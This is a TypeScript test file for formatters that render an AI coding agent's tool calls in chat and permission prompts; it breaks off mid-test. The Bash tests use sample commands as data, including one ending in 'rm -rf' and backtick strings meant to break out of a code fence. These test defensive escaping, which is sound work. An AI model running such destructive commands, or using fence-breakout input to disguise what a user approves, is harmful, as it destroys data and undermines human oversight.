/**
 * Tests for ToolFormatterRegistry and built-in formatters
 */

import { describe, it, expect, beforeEach } from 'bun:test';
import {
  ToolFormatterRegistry,
  fileToolsFormatter,
  bashToolFormatter,
  taskToolsFormatter,
  chromeToolsFormatter,
  webToolsFormatter,
  skillToolsFormatter,
  shellToolsFormatter,
  notebookToolsFormatter,
  playwrightToolsFormatter,
  figmaToolsFormatter,
  context7ToolsFormatter,
  shortenPath,
  parseMcpToolName,
  escapeRegExp,
  escapeCodeBlockContent,
  formatToolForPermission,
  // Internal helpers (exported for testing with underscore prefix)
  _formatToolUse as formatToolUse,
} from './index.js';
import { truncateWithEllipsis } from './utils.js';
import type { PlatformFormatter } from '../../platform/formatter.js';

// Mock formatter for testing
const mockFormatter: PlatformFormatter = {
  formatBold: (text: string) => `**${text}**`,
  formatItalic: (text: string) => `_${text}_`,
  formatCode: (text: string) => `\`${text}\``,
  formatCodeBlock: (text: string, lang?: string) =>
    lang ? `\`\`\`${lang}\n${text}\n\`\`\`` : `\`\`\`\n${text}\n\`\`\``,
  formatLink: (text: string, url: string) => `[${text}](${url})`,
  formatStrikethrough: (text: string) => `~~${text}~~`,
  formatMarkdown: (text: string) => text,
  formatUserMention: (userId: string) => `@${userId}`,
  formatHorizontalRule: () => '---',
  formatBlockquote: (text: string) => `> ${text}`,
  formatListItem: (text: string) => `- ${text}`,
  formatNumberedListItem: (n: number, text: string) => `${n}. ${text}`,
  formatHeading: (text: string, level: number) => `${'#'.repeat(level)} ${text}`,
  escapeText: (text: string) => text,
  formatTable: (_headers: string[], _rows: string[][]) => '',
  formatKeyValueList: (_items: [string, string, string][]) => '',
};

describe('ToolFormatterRegistry', () => {
  let registry: ToolFormatterRegistry;

  beforeEach(() => {
    registry = new ToolFormatterRegistry();
  });

  describe('register and format', () => {
    it('registers a formatter and uses it', () => {
      registry.register(fileToolsFormatter);

      const result = registry.format('Read', { file_path: '/test/file.ts' }, { formatter: mockFormatter });

      expect(result.display).toContain('Read');
      expect(result.display).toContain('file.ts');
    });

    it('falls back to generic format for unknown tools', () => {
      const result = registry.format('UnknownTool', {}, { formatter: mockFormatter });

      expect(result.display).toContain('UnknownTool');
    });

    it('handles wildcard patterns', () => {
      registry.register(chromeToolsFormatter);

      const result = registry.format(
        'mcp__claude-in-chrome__computer',
        { action: 'screenshot' },
        { formatter: mockFormatter }
      );

      expect(result.display).toContain('Chrome');
      expect(result.display).toContain('screenshot');
    });

    it('hasFormatter returns true for registered tools', () => {
      registry.register(fileToolsFormatter);

      expect(registry.hasFormatter('Read')).toBe(true);
      expect(registry.hasFormatter('Unknown')).toBe(false);
    });
  });

  describe('generic MCP formatting', () => {
    it('formats unknown MCP tools generically', () => {
      const result = registry.format(
        'mcp__custom-server__custom-tool',
        {},
        { formatter: mockFormatter }
      );

      expect(result.display).toContain('custom-tool');
      expect(result.display).toContain('custom-server');
    });

    it('uses plug emoji for generic MCP tools', () => {
      const result = registry.format(
        'mcp__my-mcp-server__some-action',
        {},
        { formatter: mockFormatter }
      );

      expect(result.display).toContain('🔌');
    });

    it('formats non-MCP unknown tools with bullet', () => {
      const result = registry.format(
        'SomeUnknownTool',
        {},
        { formatter: mockFormatter }
      );

      expect(result.display).toContain('●');
      expect(result.display).toContain('SomeUnknownTool');
    });

    it('handles MCP tools with complex server names', () => {
      const result = registry.format(
        'mcp__plugin_my_custom_plugin__do-something',
        {},
        { formatter: mockFormatter }
      );

      expect(result.display).toContain('do-something');
      expect(result.display).toContain('plugin_my_custom_plugin');
    });

    it('permission text (via the display fallback) names generic MCP tools', () => {
      // Formatters only set permissionText when it DIFFERS from display —
      // the permission consumer falls back to display otherwise.
      const result = registry.format(
        'mcp__server__tool',
        {},
        { formatter: mockFormatter }
      );

      const text = result.permissionText ?? result.display;
      expect(text).toContain('tool');
      expect(text).toContain('server');
    });
  });
});

describe('File Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  describe('Read', () => {
    it('formats Read tool', () => {
      const result = fileToolsFormatter.format('Read', { file_path: '/path/to/file.ts' }, options);

      expect(result).not.toBeNull();
      expect(result!.display).toContain('📄');
      expect(result!.display).toContain('Read');
      expect(result!.display).toContain('file.ts');
    });

    it('shortens home directory paths', () => {
      const home = process.env.HOME || '/home/user';
      const result = fileToolsFormatter.format('Read', { file_path: `${home}/test.ts` }, options);

      expect(result!.display).toContain('~');
    });
  });

  describe('Edit', () => {
    it('formats Edit tool without diff', () => {
      const result = fileToolsFormatter.format('Edit', { file_path: '/path/file.ts' }, options);

      expect(result!.display).toContain('✏️');
      expect(result!.display).toContain('Edit');
      expect(result!.isDestructive).toBe(true);
    });

    it('includes diff when detailed mode is on', () => {
      const result = fileToolsFormatter.format(
        'Edit',
        {
          file_path: '/path/file.ts',
          old_string: 'const x = 1;',
          new_string: 'const x = 2;',
        },
        { ...options, detailed: true }
      );

      expect(result!.display).toContain('diff');
      expect(result!.display).toContain('-');
      expect(result!.display).toContain('+');
    });
  });

  describe('Write', () => {
    it('formats Write tool', () => {
      const result = fileToolsFormatter.format('Write', { file_path: '/path/file.ts' }, options);

      expect(result!.display).toContain('📝');
      expect(result!.display).toContain('Write');
      expect(result!.isDestructive).toBe(true);
    });

    it('includes preview when detailed mode is on', () => {
      const result = fileToolsFormatter.format(
        'Write',
        {
          file_path: '/path/file.ts',
          content: 'line1\nline2\nline3',
        },
        { ...options, detailed: true }
      );

      expect(result!.display).toContain('3 lines');
      expect(result!.display).toContain('line1');
    });
  });

  describe('Glob', () => {
    it('formats Glob tool', () => {
      const result = fileToolsFormatter.format('Glob', { pattern: '**/*.ts' }, options);

      expect(result!.display).toContain('🔍');
      expect(result!.display).toContain('Glob');
      expect(result!.display).toContain('**/*.ts');
    });
  });

  describe('Grep', () => {
    it('formats Grep tool', () => {
      const result = fileToolsFormatter.format('Grep', { pattern: 'TODO' }, options);

      expect(result!.display).toContain('🔎');
      expect(result!.display).toContain('Grep');
      expect(result!.display).toContain('TODO');
    });
  });
});

describe('Bash Formatter', () => {
  const options = { formatter: mockFormatter };

  it('formats Bash command', () => {
    const result = bashToolFormatter.format('Bash', { command: 'ls -la' }, options);

    expect(result!.display).toContain('💻');
    expect(result!.display).toContain('Bash');
    expect(result!.display).toContain('ls -la');
    expect(result!.isDestructive).toBe(true);
  });

  it('truncates long commands', () => {
    const longCommand = 'x'.repeat(100);
    const result = bashToolFormatter.format('Bash', { command: longCommand }, options);

    expect(result!.display).toContain('...');
    expect(result!.display!.length).toBeLessThan(longCommand.length);
  });

  it('shows the full command in the permission prompt (not the 100-char display cut)', () => {
    // A realistic compound command well over the old 100-char cap: the user
    // must be able to see the tail (the part that actually matters) before
    // approving.
    const command = `npm view claude-threads version 2>/dev/null; echo "---"; ${'x'.repeat(200)}; rm -rf /tmp/scratch`;
    const result = bashToolFormatter.format('Bash', { command }, options);

    expect(result!.permissionText).toContain(command);
    expect(result!.permissionText).not.toContain('...');
  });

  it('still caps a pathological command in the permission prompt', () => {
    const command = 'y'.repeat(5000);
    const result = bashToolFormatter.format('Bash', { command }, options);

    expect(result!.permissionText).toContain('[... truncated]');
    expect(result!.permissionText!.length).toBeLessThan(2000);
  });

  it('renders the permission command as a fenced block so backticks cannot break out', () => {
    const command = 'echo `whoami` && printf "```"';
    const result = bashToolFormatter.format('Bash', { command }, options);

    // Triple backticks inside the command are defused; single backticks are
    // harmless inside a fenced block.
    expect(result!.permissionText).toContain('```bash');
    expect(result!.permissionText).not.toContain('printf "```"');
    expect(result!.permissionText).toContain('echo `whoami`');
  });

  it('defuses arbitrarily long backtick runs (a single pass would recreate a fence)', () => {
    const command = 'printf "`````" && echo ````';
    const result = bashToolFormatter.format('Bash', { command }, options);

    // No triple-backtick run may survive inside the fenced block.
    const inner = result!.permissionText!.split('```bash')[1] ?? '';
    expect(inner.replace(/```$/, '')).not.toContain('```');
  });

  it('never cuts inside a surrogate pair when truncating the permission command', () => {
    // The single BMP prefix forces the cut onto an odd UTF-16 index: a naive
    // substring(0, N) would slice mid-pair and leave a lone high surrogate.
    const command = 'a' + '\u{1F600}'.repeat(1600); // astral emoji, 2 UTF-16 units each
    const result = bashToolFormatter.format('Bash', { command }, options);

    expect(result!.permissionText).toContain('[... truncated]');
    // A mid-pair cut leaves a lone surrogate, making the string ill-formed.
    // With the /u flag, paired surrogates form a single code point outside
    // this range, so the class only matches LONE surrogates (equivalent to
    // !isWellFormed(), which tsconfig's ES2022 target does not know yet).
    expect(/[\uD800-\uDFFF]/u.test(result!.permissionText!)).toBe(false);
  });

  const longCommand = `ssh -i ~/.ssh/proxmox root@192.168.0.15 'pct exec 101 -- bash -c "cd /srv && git pull && systemctl restart app && systemctl status app --no-pager"'`;

  it('keeps a truncated command on one line outside detailed mode', () => {
    const result = bashToolFormatter.format('Bash', { command: longCommand }, options);

    expect(result!.display).toContain('...');
    expect(result!.display).not.toContain('\n');
  });

  it('adds the full command verbatim below a long one in detailed mode', () => {
    const result = bashToolFormatter.format('Bash', { command: longCommand }, { ...options, detailed: true });

    const [inline, ...rest] = result!.display!.split('\n');
    expect(inline).toContain('...');
    // The quoted && stays on the line it was written on.
    expect(rest).toEqual(['```bash', longCommand, '```']);
  });

  it('keeps a heredoc and its indentation intact in the block', () => {
    const command = "python3 - <<'PY'\nfor x in range(3):\n    if x:\n        print(x)\nPY";
    const result = bashToolFormatter.format('Bash', { command }, { ...options, detailed: true });

    expect(result!.display).toContain('```bash\n' + command + '\n```');
  });

  it('keeps a command just past the inline cap on one line in detailed mode', () => {
    const command = `journalctl -u strata.service --since "-10min" --no-pager | tail -40`;
    const result = bashToolFormatter.format('Bash', { command }, { ...options, detailed: true });

    expect(result!.display).toContain('...');
    expect(result!.display).not.toContain('\n');
  });

  it('adds no block for a short command in detailed mode', () => {
    const result = bashToolFormatter.format('Bash', { command: 'ls -la' }, { ...options, detailed: true });

    expect(result!.display).not.toContain('\n');
  });

  it('caps the full-command block like the permission prompt', () => {
    const result = bashToolFormatter.format('Bash', { command: 'y'.repeat(5000) }, { ...options, detailed: true });

    expect(result!.display).toContain('[... truncated]');
    expect(result!.display!.length).toBeLessThan(2500);
  });

  it('defuses backtick fences in the full-command block', () => {
    const command = `printf "\`\`\`" && ${'x'.repeat(150)}`;
    const result = bashToolFormatter.format('Bash', { command }, { ...options, detailed: true });

    const inner = result!.display!.split('```bash')[1] ?? '';
    expect(inner.replace(/```$/, '')).not.toContain('```');
  });

  it('shortens worktree paths in commands', () => {
    const result = bashToolFormatter.format(
      'Bash',
      { command: 'cat /path/to/worktree/file.ts' },
      {
        ...options,
        worktreeInfo: { path: '/path/to/worktree', branch: 'feature' },
      }
    );

    expect(result!.display).toContain('[feature]');
  });
});

describe('Task Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  it('hides TodoWrite', () => {
    const result = taskToolsFormatter.format('TodoWrite', {}, options);

    expect(result!.display).toBeNull();
    expect(result!.hidden).toBe(true);
  });

  it('hides Task', () => {
    const result = taskToolsFormatter.format('Task', {}, options);

    expect(result!.display).toBeNull();
    expect(result!.hidden).toBe(true);
  });

  it('formats EnterPlanMode', () => {
    const result = taskToolsFormatter.format('EnterPlanMode', {}, options);

    expect(result!.display).toContain('📋');
    expect(result!.display).toContain('Planning');
  });

  it('hides ExitPlanMode', () => {
    const result = taskToolsFormatter.format('ExitPlanMode', {}, options);

    expect(result!.display).toBeNull();
    expect(result!.hidden).toBe(true);
  });

  it('gives ExitPlanMode a permissionText carrying the plan', () => {
    const result = taskToolsFormatter.format(
      'ExitPlanMode',
      { plan: 'Step 1: do the thing\nStep 2: verify' },
      options
    );

    expect(result!.hidden).toBe(true);
    expect(result!.permissionText).toContain('Plan approval requested');
    expect(result!.permissionText).toContain('Step 1: do the thing');
  });

  it('falls back to a bare header when ExitPlanMode has no plan', () => {
    const result = taskToolsFormatter.format('ExitPlanMode', {}, options);
    expect(result!.permissionText).toContain('Plan approval requested');
    expect(result!.permissionText).not.toContain('undefined');
  });

  it('truncates long plans and re-balances an unclosed code fence', () => {
    // A plan whose 1500-char cut lands inside a ``` block: the reaction
    // legend appended after permissionText must not be swallowed into it.
    const plan = 'Intro\n```bash\n' + 'echo line\n'.repeat(400) + '```\n';
    const result = taskToolsFormatter.format('ExitPlanMode', { plan }, options);

    const text = result!.permissionText!;
    expect(text).toContain('…');
    expect(text.length).toBeLessThan(1700);
    // Even number of fence delimiters → anything appended after renders
    // outside code
    expect((text.match(/^```/gm) || []).length % 2).toBe(0);
  });

  it('never rewrites an untruncated plan (inline ``` mentions are not fences)', () => {
    // Short plan with an odd count of inline triple-backtick mentions —
    // rendered fine as authored; "balancing" it would OPEN a code block
    // that swallows the reaction legend.
    const plan = 'Users can escape fences by typing ``` in their message.';
    const result = taskToolsFormatter.format('ExitPlanMode', { plan }, options);

    expect(result!.permissionText).toContain(plan);
    expect(result!.permissionText).not.toContain('…');
    expect(result!.permissionText!.endsWith('```')).toBe(false);
  });

  it('does not add an ellipsis to an emoji-heavy plan that is not actually cut', () => {
    // 800 emoji: UTF-16 length 1600 (> 1500) but only 800 code points —
    // nothing is removed, so no ellipsis and no fence rewriting.
    const plan = '🎉'.repeat(800);
    const result = taskToolsFormatter.format('ExitPlanMode', { plan }, options);

    expect(result!.permissionText).toContain(plan);
    expect(result!.permissionText).not.toContain('…');
  });

  it('hides AskUserQuestion', () => {
    const result = taskToolsFormatter.format('AskUserQuestion', {}, options);

    expect(result!.display).toBeNull();
    expect(result!.hidden).toBe(true);
  });
});

describe('Chrome Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  it('formats computer screenshot', () => {
    const result = chromeToolsFormatter.format(
      'mcp__claude-in-chrome__computer',
      { action: 'screenshot' },
      options
    );

    expect(result!.display).toContain('🌐');
    expect(result!.display).toContain('Chrome');
    expect(result!.display).toContain('screenshot');
  });

  it('formats computer click with coordinates', () => {
    const result = chromeToolsFormatter.format(
      'mcp__claude-in-chrome__computer',
      { action: 'left_click', coordinate: [100, 200] },
      options
    );

    expect(result!.display).toContain('left_click');
    expect(result!.display).toContain('100');
    expect(result!.display).toContain('200');
  });

  it('formats navigate', () => {
    const result = chromeToolsFormatter.format(
      'mcp__claude-in-chrome__navigate',
      { url: 'https://example.com/page' },
      options
    );

    expect(result!.display).toContain('navigate');
    expect(result!.display).toContain('example.com');
  });

  it('formats read_page', () => {
    const result = chromeToolsFormatter.format(
      'mcp__claude-in-chrome__read_page',
      { filter: 'interactive' },
      options
    );

    expect(result!.display).toContain('read_page');
    expect(result!.display).toContain('interactive');
  });

  it('formats find', () => {
    const result = chromeToolsFormatter.format(
      'mcp__claude-in-chrome__find',
      { query: 'login button' },
      options
    );

    expect(result!.display).toContain('find');
    expect(result!.display).toContain('login button');
  });
});

describe('Web Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  it('formats WebFetch', () => {
    const result = webToolsFormatter.format(
      'WebFetch',
      { url: 'https://example.com/api' },
      options
    );

    expect(result!.display).toContain('🌐');
    expect(result!.display).toContain('Fetching');
    expect(result!.display).toContain('example.com');
  });

  it('formats WebSearch', () => {
    const result = webToolsFormatter.format(
      'WebSearch',
      { query: 'typescript best practices' },
      options
    );

    expect(result!.display).toContain('🔍');
    expect(result!.display).toContain('Searching');
    expect(result!.display).toContain('typescript');
  });
});

describe('Skill Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  describe('basic skill invocation', () => {
    it('formats simple skill without namespace', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'commit' },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.display).toContain('⚡');
      expect(result!.display).toContain('**Skill**');
      expect(result!.display).toContain('`/commit`');
    });

    it('formats skill with namespace', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'ralph-loop:ralph-loop' },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.display).toContain('⚡');
      expect(result!.display).toContain('**Skill**');
      expect(result!.display).toContain('`/ralph-loop`');
      expect(result!.display).toContain('_(ralph-loop)_');
    });

    it('formats skill with different namespace and command', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'ms-office-suite:pdf' },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.display).toContain('`/pdf`');
      expect(result!.display).toContain('_(ms-office-suite)_');
    });
  });

  describe('skill with arguments', () => {
    it('formats skill with short arguments', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'review-pr', args: '123' },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.display).toContain('`/review-pr`');
      expect(result!.display).toContain('"123"');
    });

    it('formats skill with longer arguments', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'ralph-loop:ralph-loop', args: 'Build a REST API for todos' },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.display).toContain('`/ralph-loop`');
      expect(result!.display).toContain('"Build a REST API for todos"');
    });

    it('truncates very long arguments', () => {
      const longArgs = 'a'.repeat(100);
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'commit', args: longArgs },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.display).toContain('...');
      // Should be truncated to ~80 chars
      expect(result!.display!.length).toBeLessThan(150);
    });
  });

  describe('permission text', () => {
    it('includes full skill name in permission text', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'ralph-loop:ralph-loop', args: 'Build API' },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.permissionText).toContain('`ralph-loop:ralph-loop`');
      expect(result!.permissionText).toContain('with args: "Build API"');
    });

    it('permission text without args', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'commit' },
        options
      );

      expect(result).not.toBeNull();
      expect(result!.permissionText).toContain('`commit`');
      expect(result!.permissionText).not.toContain('with args');
    });
  });

  describe('edge cases', () => {
    it('handles missing skill name', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        {},
        options
      );

      expect(result).not.toBeNull();
      expect(result!.display).toContain('`/unknown`');
    });

    it('handles empty args', () => {
      const result = skillToolsFormatter.format(
        'Skill',
        { skill: 'commit', args: '' },
        options
      );

      expect(result).not.toBeNull();
      // Empty args should not be displayed
      expect(result!.display).not.toContain('""');
    });

    it('returns null for non-Skill tools', () => {
      const result = skillToolsFormatter.format(
        'NotSkill',
        { skill: 'commit' },
        options
      );

      expect(result).toBeNull();
    });
  });

  describe('registry integration', () => {
    it('is properly registered in the registry', () => {
      const registry = new ToolFormatterRegistry();
      registry.register(skillToolsFormatter);

      expect(registry.hasFormatter('Skill')).toBe(true);
    });

    it('formats through the default registry', () => {
      // The default registry should have skillToolsFormatter registered
      const result = formatToolUse('Skill', { skill: 'commit' }, mockFormatter);

      expect(result).not.toBeNull();
      expect(result).toContain('⚡');
      expect(result).toContain('Skill');
      expect(result).toContain('/commit');
    });
  });
});

describe('Shell Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  describe('TaskOutput', () => {
    it('formats TaskOutput with task_id', () => {
      const result = shellToolsFormatter.format(
        'TaskOutput',
        { task_id: 'be8102a', block: true, timeout: 60000 },
        options
      );

      expect(result!.display).toContain('📋');
      expect(result!.display).toContain('TaskOutput');
      expect(result!.display).toContain('be8102a');
    });

    it('shows timeout in seconds', () => {
      const result = shellToolsFormatter.format(
        'TaskOutput',
        { task_id: 'abc123', block: true, timeout: 180000 },
        options
      );

      expect(result!.display).toContain('180s');
    });

    it('shows non-blocking indicator', () => {
      const result = shellToolsFormatter.format(
        'TaskOutput',
        { task_id: 'abc123', block: false },
        options
      );

      expect(result!.display).toContain('non-blocking');
    });

    it('handles missing task_id gracefully', () => {
      const result = shellToolsFormatter.format('TaskOutput', {}, options);

      expect(result!.display).toContain('unknown');
    });

    it('is not marked as destructive', () => {
      const result = shellToolsFormatter.format(
        'TaskOutput',
        { task_id: 'abc123' },
        options
      );

      expect(result!.isDestructive).toBeUndefined();
    });
  });

  describe('KillShell', () => {
    it('formats KillShell with shell_id', () => {
      const result = shellToolsFormatter.format(
        'KillShell',
        { shell_id: 'be8102a' },
        options
      );

      expect(result!.display).toContain('🛑');
      expect(result!.display).toContain('KillShell');
      expect(result!.display).toContain('be8102a');
    });

    it('is marked as destructive', () => {
      const result = shellToolsFormatter.format(
        'KillShell',
        { shell_id: 'abc123' },
        options
      );

      expect(result!.isDestructive).toBe(true);
    });

    it('handles missing shell_id gracefully', () => {
      const result = shellToolsFormatter.format('KillShell', {}, options);

      expect(result!.display).toContain('unknown');
    });
  });

  it('returns null for unknown tools', () => {
    const result = shellToolsFormatter.format('UnknownTool', {}, options);
    expect(result).toBeNull();
  });

  describe('BashOutput', () => {
    it('formats BashOutput with bash_id', () => {
      const result = shellToolsFormatter.format(
        'BashOutput',
        { bash_id: 'd0a0bf' },
        options
      );

      expect(result!.display).toContain('💻');
      expect(result!.display).toContain('BashOutput');
      expect(result!.display).toContain('d0a0bf');
    });

    it('shows wait time in seconds', () => {
      const result = shellToolsFormatter.format(
        'BashOutput',
        { bash_id: 'abc123', block: true, wait_up_to: 30 },
        options
      );

      expect(result!.display).toContain('30s');
    });

    it('shows non-blocking indicator', () => {
      const result = shellToolsFormatter.format(
        'BashOutput',
        { bash_id: 'abc123', block: false },
        options
      );

      expect(result!.display).toContain('non-blocking');
    });

    it('handles missing bash_id gracefully', () => {
      const result = shellToolsFormatter.format('BashOutput', {}, options);

      expect(result!.display).toContain('unknown');
    });
  });
});

describe('Notebook Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  it('formats NotebookEdit with path and cell info', () => {
    const result = notebookToolsFormatter.format(
      'NotebookEdit',
      {
        notebook_path: '/path/to/notebook.ipynb',
        cell_id: 'cell-29',
        edit_mode: 'replace',
        cell_type: 'code',
      },
      options
    );

    expect(result!.display).toContain('📓');
    expect(result!.display).toContain('NotebookEdit');
    expect(result!.display).toContain('notebook.ipynb');
    expect(result!.display).toContain('cell-29');
  });

  it('shows insert emoji for insert mode', () => {
    const result = notebookToolsFormatter.format(
      'NotebookEdit',
      { notebook_path: '/path/notebook.ipynb', edit_mode: 'insert', cell_type: 'markdown' },
      options
    );

    expect(result!.display).toContain('➕');
    expect(result!.display).toContain('insert');
  });

  it('shows delete emoji and marks as destructive for delete mode', () => {
    const result = notebookToolsFormatter.format(
      'NotebookEdit',
      { notebook_path: '/path/notebook.ipynb', edit_mode: 'delete' },
      options
    );

    expect(result!.display).toContain('🗑️');
    expect(result!.isDestructive).toBe(true);
  });

  it('returns null for unknown tools', () => {
    const result = notebookToolsFormatter.format('UnknownTool', {}, options);
    expect(result).toBeNull();
  });
});

describe('Playwright Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  it('formats browser_navigate with domain', () => {
    const result = playwrightToolsFormatter.format(
      'mcp__playwright__browser_navigate',
      { url: 'https://example.com/page' },
      options
    );

    expect(result!.display).toContain('🎭');
    expect(result!.display).toContain('Playwright');
    expect(result!.display).toContain('navigate');
    expect(result!.display).toContain('example.com');
  });

  it('formats browser_take_screenshot', () => {
    const result = playwrightToolsFormatter.format(
      'mcp__playwright__browser_take_screenshot',
      { filename: 'test.png', fullPage: true },
      options
    );

    expect(result!.display).toContain('screenshot');
    expect(result!.display).toContain('test.png');
    expect(result!.display).toContain('full page');
  });

  it('formats browser_wait_for with time', () => {
    const result = playwrightToolsFormatter.format(
      'mcp__playwright__browser_wait_for',
      { time: 5000 },
      options
    );

    expect(result!.display).toContain('wait');
    expect(result!.display).toContain('5000ms');
  });

  it('formats browser_close', () => {
    const result = playwrightToolsFormatter.format(
      'mcp__playwright__browser_close',
      {},
      options
    );

    expect(result!.display).toContain('close');
  });

  it('formats browser_run_code as destructive', () => {
    const result = playwrightToolsFormatter.format(
      'mcp__playwright__browser_run_code',
      { code: 'document.body.innerHTML = ""' },
      options
    );

    expect(result!.display).toContain('run');
    expect(result!.isDestructive).toBe(true);
  });

  it('returns null for non-playwright tools', () => {
    const result = playwrightToolsFormatter.format('mcp__other__tool', {}, options);
    expect(result).toBeNull();
  });
});

describe('Figma Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  it('formats get_screenshot with node reference', () => {
    const result = figmaToolsFormatter.format(
      'mcp__plugin_figma_figma__get_screenshot',
      { fileKey: 'abc123xyz', nodeId: '48-2135' },
      options
    );

    expect(result!.display).toContain('🎨');
    expect(result!.display).toContain('Figma');
    expect(result!.display).toContain('screenshot');
    expect(result!.display).toContain('node:48-2135');
  });

  it('formats get_metadata', () => {
    const result = figmaToolsFormatter.format(
      'mcp__plugin_figma_figma__get_metadata',
      { fileKey: 'abc123', nodeId: '100-200' },
      options
    );

    expect(result!.display).toContain('metadata');
  });

  it('formats get_design_context', () => {
    const result = figmaToolsFormatter.format(
      'mcp__plugin_figma_figma__get_design_context',
      { fileKey: 'abc123', nodeId: '100-200' },
      options
    );

    expect(result!.display).toContain('context');
  });

  it('supports legacy mcp__figma__ prefix', () => {
    const result = figmaToolsFormatter.format(
      'mcp__figma__get_screenshot',
      { fileKey: 'abc123' },
      options
    );

    expect(result!.display).toContain('🎨');
    expect(result!.display).toContain('Figma');
  });

  it('returns null for non-figma tools', () => {
    const result = figmaToolsFormatter.format('mcp__other__tool', {}, options);
    expect(result).toBeNull();
  });
});

describe('Context7 Tools Formatter', () => {
  const options = { formatter: mockFormatter };

  it('formats resolve-library-id', () => {
    const result = context7ToolsFormatter.format(
      'mcp__plugin_context7_context7__resolve-library-id',
      { libraryName: 'react', query: 'hooks' },
      options
    );

    expect(result!.display).toContain('📚');
    expect(result!.display).toContain('Context7');
    expect(result!.display).toContain('resolve');
    expect(result!.display).toContain('react');
  });

  it('formats query-docs with library and query', () => {
    const result = context7ToolsFormatter.format(
      'mcp__plugin_context7_context7__query-docs',
      { libraryId: '/vercel/next.js', query: 'server components' },
      options
    );

    expect(result!.display).toContain('next.js');
    expect(result!.display).toContain('server components');
  });

  it('formats get-library-docs', () => {
    const result = context7ToolsFormatter.format(
      'mcp__plugin_context7_context7__get-library-docs',
      { context7CompatibleLibraryID: '/facebook/react', topic: 'hooks' },
      options
    );

    expect(result!.display).toContain('react');
    expect(result!.display).toContain('hooks');
  });

  it('returns null for non-context7 tools', () => {
    const result = context7ToolsFormatter.format('mcp__other__tool', {}, options);
    expect(result).toBeNull();
  });
});

describe('Utility Functions', () => {
  describe('shortenPath', () => {
    it('replaces home directory with ~', () => {
      const home = process.env.HOME || '/home/user';
      const result = shortenPath(`${home}/documents/file.ts`);

      expect(result).toStartWith('~');
      expect(result).toContain('documents/file.ts');
    });

    it('uses worktree context when provided', () => {
      const result = shortenPath('/worktree/path/src/file.ts', undefined, {
        path: '/worktree/path',
        branch: 'feature-branch',
      });

      expect(result).toBe('[feature-branch]/src/file.ts');
    });

    it('shortens long worktree paths from ~/.claude-threads/worktrees/', () => {
      // This tests the actual format of worktree directories created by claude-threads
      const worktreePath = '/Users/anneschuth/.claude-threads/worktrees/Users-anneschuth-claude-threads--refactor-platform-abstraction-layer-c7287c11';
      const filePath = `${worktreePath}/src/operations/tool-formatters/file.ts`;

      const result = shortenPath(filePath, undefined, {
        path: worktreePath,
        branch: 'refactor/platform-abstraction-layer',
      });

      expect(result).toBe('[refactor/platform-abstraction-layer]/src/operations/tool-formatters/file.ts');
    });

    it('shortens exact worktree path match', () => {
      const worktreePath = '/Users/anneschuth/.claude-threads/worktrees/Users-anneschuth-claude-threads--branch-abc12345';

      const result = shortenPath(worktreePath, undefined, {
        path: worktreePath,
        branch: 'feature/my-branch',
      });

      expect(result).toBe('[feature/my-branch]/');
    });

    it('handles empty path', () => {
      expect(shortenPath('')).toBe('');
    });
  });

  describe('parseMcpToolName', () => {
    it('parses valid MCP tool names', () => {
      const result = parseMcpToolName('mcp__server__tool');

      expect(result).not.toBeNull();
      expect(result!.server).toBe('server');
      expect(result!.tool).toBe('tool');
    });

    it('handles tool names with multiple underscores', () => {
      const result = parseMcpToolName('mcp__server__tool__with__underscores');

      expect(result).not.toBeNull();
      expect(result!.server).toBe('server');
      expect(result!.tool).toBe('tool__with__underscores');
    });

    it('returns null for non-MCP tools', () => {
      expect(parseMcpToolName('Read')).toBeNull();
      expect(parseMcpToolName('Bash')).toBeNull();
    });

    it('returns null for malformed MCP names', () => {
      expect(parseMcpToolName('mcp__')).toBeNull();
      expect(parseMcpToolName('mcp__server')).toBeNull();
    });
  });

  describe('escapeRegExp', () => {
    it('escapes special regex characters', () => {
      expect(escapeRegExp('.*+?^${}()|[]\\'))
        .toBe('\\.\\*\\+\\?\\^\\$\\{\\}\\(\\)\\|\\[\\]\\\\');
    });

    it('leaves normal characters unchanged', () => {
      expect(escapeRegExp('abc123')).toBe('abc123');
    });

    it('handles empty string', () => {
      expect(escapeRegExp('')).toBe('');
    });

    it('escapes path with special characters', () => {
      expect(escapeRegExp('/path/to/file.ts')).toBe('/path/to/file\\.ts');
    });
  });

  describe('truncateWithEllipsis', () => {
    it('returns original string if shorter than max', () => {
      expect(truncateWithEllipsis('short', 10)).toBe('short');
    });

    it('returns original string if equal to max', () => {
      expect(truncateWithEllipsis('exact', 5)).toBe('exact');
    });

    it('truncates and adds ellipsis if longer than max', () => {
      expect(truncateWithEllipsis('this is a long string', 10)).toBe('this is a ...');
    });

    it('handles empty string', () => {
      expect(truncateWithEllipsis('', 10)).toBe('');
    });

    it('handles max of 0', () => {
      expect(truncateWithEllipsis('test', 0)).toBe('...');
    });
  });

  describe('escapeCodeBlockContent', () => {
    it('escapes triple backticks', () => {
      expect(escapeCodeBlockContent('```code```')).toBe('` ``code` ``');
    });

    it('leaves normal content unchanged', () => {
      expect(escapeCodeBlockContent('normal content')).toBe('normal content');
    });

    it('handles multiple triple backticks', () => {
      expect(escapeCodeBlockContent('```a``` and ```b```'))
        .toBe('` ``a` `` and ` ``b` ``');
    });

    it('handles single and double backticks unchanged', () => {
